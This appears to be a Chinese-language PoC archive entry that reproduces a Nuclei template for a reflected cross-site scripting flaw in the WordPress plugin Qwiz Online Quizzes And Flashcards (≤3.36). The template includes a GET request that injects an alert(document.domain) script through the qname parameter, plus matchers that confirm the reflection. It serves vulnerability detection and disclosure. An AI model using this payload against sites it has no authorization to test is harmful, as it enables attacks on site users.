---
title: 'wp-qwiz-online-xss: Qwiz Online Quizzes And Flashcards <= 3.36 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Qwiz Online Quizzes And Flashcards
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-qwiz-online-xss.yaml
biupoc_url: https://poc.biu.life/ti/y3JVKTyrHvniNEnrKxl7Yas-H7ReOHkAjsKNNXDbGWJtXptMMqYqEvcKtmgt2L3NtiQI9IRzqMxmZJJZLdpJc52-Hp35sBTbydW_mw3xCK0a3XCOjVc5sPEP7m0WbpE_p3ML3U58_xE
references:
- https://wpscan.com/vulnerability/d3c10f69-87b6-43fd-bcbc-c2d35b683ff4/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-qwizcards-online-quizzes-and-flashcards-cross-site-scripting-3-36/
- https://patchstack.com/database/wordpress/plugin/qwiz-online-quizzes-and-flashcards/vulnerability/wordpress-qwizcards-plugin-3-36-unauthenticated-reflected-cross-site-scripting-xss-vulnerability
- https://cxsecurity.com/issue/WLB-2019090077
- https://wpscan.com/plugin/qwiz-online-quizzes-and-flashcards/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/qwiz-online-quizzes-and-flashcards/qwiz-online-quizzes-and-flashcards-337-reflected-cross-site-scripting
- https://packetstormsecurity.com/files/154403/WordPress-Qwiz-Online-Quizzes-And-Flashcards-3.36-Cross-Site-Scripting.html
- https://s4e.io/tools/qwiz-online-quizzes-and-flashcards-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2019/09/qwiz-online-quizzes-xss-3-37-2108fa06
---

# wp-qwiz-online-xss: Qwiz Online Quizzes And Flashcards <= 3.36 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y3JVKTyrHvniNEnrKxl7Yas-H7ReOHkAjsKNNXDbGWJtXptMMqYqEvcKtmgt2L3NtiQI9IRzqMxmZJJZLdpJc52-Hp35sBTbydW_mw3xCK0a3XCOjVc5sPEP7m0WbpE_p3ML3U58_xE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Qwiz Online Quizzes And Flashcards
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The qname, i_qwiz, session_id and username parameters passed to the registration_complete.php file are affected by XSS issues.

## PoC

```yaml
id: wp-qwiz-online-xss

info:
  name: Qwiz Online Quizzes And Flashcards <= 3.36 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The qname, i_qwiz, session_id and username parameters passed to the registration_complete.php file are affected by XSS issues.
  remediation: Fixed in version 3.37
  reference:
    - https://wpscan.com/vulnerability/d3c10f69-87b6-43fd-bcbc-c2d35b683ff4
    - https://packetstormsecurity.com/files/154403/
    - https://wordpress.org/plugins/qwiz-online-quizzes-and-flashcards/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/wp-content/plugins/qwiz-online-quizzes-and-flashcards/"
  tags: wordpress,wp-plugin,wp,wpscan,packetstorm,qwiz-online-quizzes-and-flashcards,xss,vuln

http:
  - raw:
      - |
        GET /wp-content/plugins/qwiz-online-quizzes-and-flashcards/registration_complete.php?&qname=%3C/script%3E%3Cscript%3Ealert(document.domain)%3C/script%3E HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "quizzes/flashcard", "</script><script>alert(document.domain)</script>")'
        condition: and
# digest: 4b0a004830460221009716182396a618485b1022dad1e733096c16674f77a5281bc12bac3e5cea981b022100a91ec0eee45388fbc2f1581aa5dae153eba3bb37fe931f63d24c99a473340619:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-qwiz-online-xss-qwiz-online-quizzes-and-flashcards-3-36-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-qwiz-online-xss-qwiz-online-quizzes-and-flashcards-3-36-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-qwiz-online-xss.yaml
- https://wpscan.com/vulnerability/d3c10f69-87b6-43fd-bcbc-c2d35b683ff4/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-qwizcards-online-quizzes-and-flashcards-cross-site-scripting-3-36/
- https://patchstack.com/database/wordpress/plugin/qwiz-online-quizzes-and-flashcards/vulnerability/wordpress-qwizcards-plugin-3-36-unauthenticated-reflected-cross-site-scripting-xss-vulnerability
- https://cxsecurity.com/issue/WLB-2019090077
- https://wpscan.com/plugin/qwiz-online-quizzes-and-flashcards/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/qwiz-online-quizzes-and-flashcards/qwiz-online-quizzes-and-flashcards-337-reflected-cross-site-scripting
- https://packetstormsecurity.com/files/154403/WordPress-Qwiz-Online-Quizzes-And-Flashcards-3.36-Cross-Site-Scripting.html
- https://s4e.io/tools/qwiz-online-quizzes-and-flashcards-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2019/09/qwiz-online-quizzes-xss-3-37-2108fa06
